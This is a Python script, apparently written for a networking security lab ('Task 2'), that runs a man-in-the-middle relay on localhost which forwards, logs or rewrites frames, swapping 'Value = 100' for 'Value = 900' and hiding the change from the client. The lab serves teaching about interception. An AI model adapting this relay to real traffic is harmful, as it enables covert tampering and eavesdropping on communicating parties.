"""Man-in-the-Middle attacker for Task 2. Sits between the client and the real
server, relays the frames from socket_app, and can forward, read, or change them."""

import argparse
import logging
import socket
import socketserver
from threading import Thread

from socket_app import Channel

LOG = logging.getLogger("mitm")

LISTEN_ADDRESS = ("127.0.0.1", 8000)  # where the client connects
SERVER_ADDRESS = ("127.0.0.1", 8002)  # where the real server listens


class Settings:
    """Store the attack mode and the values that modify mode swaps."""

    def __init__(self, mode, old, new):
        self.mode = mode
        self.old = old
        self.new = new


def transform(frame, settings, direction):
    """Decide what frame to forward: unchanged, logged, or rewritten."""
    text = frame.decode("ascii", "replace")
    if settings.mode == "forward":
        return frame
    if settings.mode == "intercept":
        LOG.info("[%s] %s", direction, text)
        return frame
    toward_server = direction.startswith("client")
    if toward_server and frame == settings.old:
        LOG.warning(
            "[%s] rewriting %s -> %s",
            direction,
            settings.old.decode(),
            settings.new.decode(),
        )
        return settings.new
    if not toward_server and frame == settings.new:
        LOG.warning(
            "[%s] hiding echo %s -> %s",
            direction,
            settings.new.decode(),
            settings.old.decode(),
        )
        return settings.old
    LOG.info("[%s] %s", direction, text)
    return frame


def relay(source, destination, settings, direction, stop):
    """Pass frames from one side to the other until the connection closes."""
    try:
        while True:
            destination.send(transform(source.receive(), settings, direction))
    except (EOFError, OSError, ValueError):
        pass
    finally:
        stop()


class Handler(socketserver.BaseRequestHandler):
    """Handle one client by relaying it to the real server in both directions."""

    def handle(self):
        client_sock = self.request
        with socket.create_connection(self.server.upstream, timeout=5) as server_sock:
            client = Channel(client_sock.makefile("rwb"))
            server = Channel(server_sock.makefile("rwb"))

            def stop():
                for sock in (client_sock, server_sock):
                    try:
                        sock.shutdown(socket.SHUT_RDWR)
                    except OSError:
                        pass

            settings = self.server.settings
            up = Thread(
                target=relay, args=(client, server, settings, "client -> server", stop)
            )
            down = Thread(
                target=relay, args=(server, client, settings, "server -> client", stop)
            )
            up.start()
            down.start()
            up.join()
            down.join()


class MITM(socketserver.ThreadingTCPServer):
    """TCP server that accepts clients and holds the attacker settings."""

    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, listen, upstream, settings):
        super().__init__(listen, Handler)
        self.upstream = upstream
        self.settings = settings


def main():
    """Read the command-line options and run the attacker until Ctrl-C."""
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--mode", choices=["forward", "intercept", "modify"], default="forward"
    )
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument(
        "--listen-port",
        type=int,
        default=LISTEN_ADDRESS[1],
        help="port the client connects to",
    )
    parser.add_argument(
        "--server-port",
        type=int,
        default=SERVER_ADDRESS[1],
        help="port the real server listens on",
    )
    parser.add_argument(
        "--old", default="Value = 100", help="value to replace in modify mode"
    )
    parser.add_argument(
        "--new", default="Value = 900", help="replacement value in modify mode"
    )
    args = parser.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(name)s %(levelname)s %(message)s")
    settings = Settings(args.mode, args.old.encode("ascii"), args.new.encode("ascii"))
    listen = (args.host, args.listen_port)
    upstream = (args.host, args.server_port)
    with MITM(listen, upstream, settings) as attacker:
        LOG.info("%s mode: client -> %s -> real server %s", args.mode, listen, upstream)
        try:
            attacker.serve_forever()
        except KeyboardInterrupt:
            LOG.info("attacker stopped")


if __name__ == "__main__":
    main()
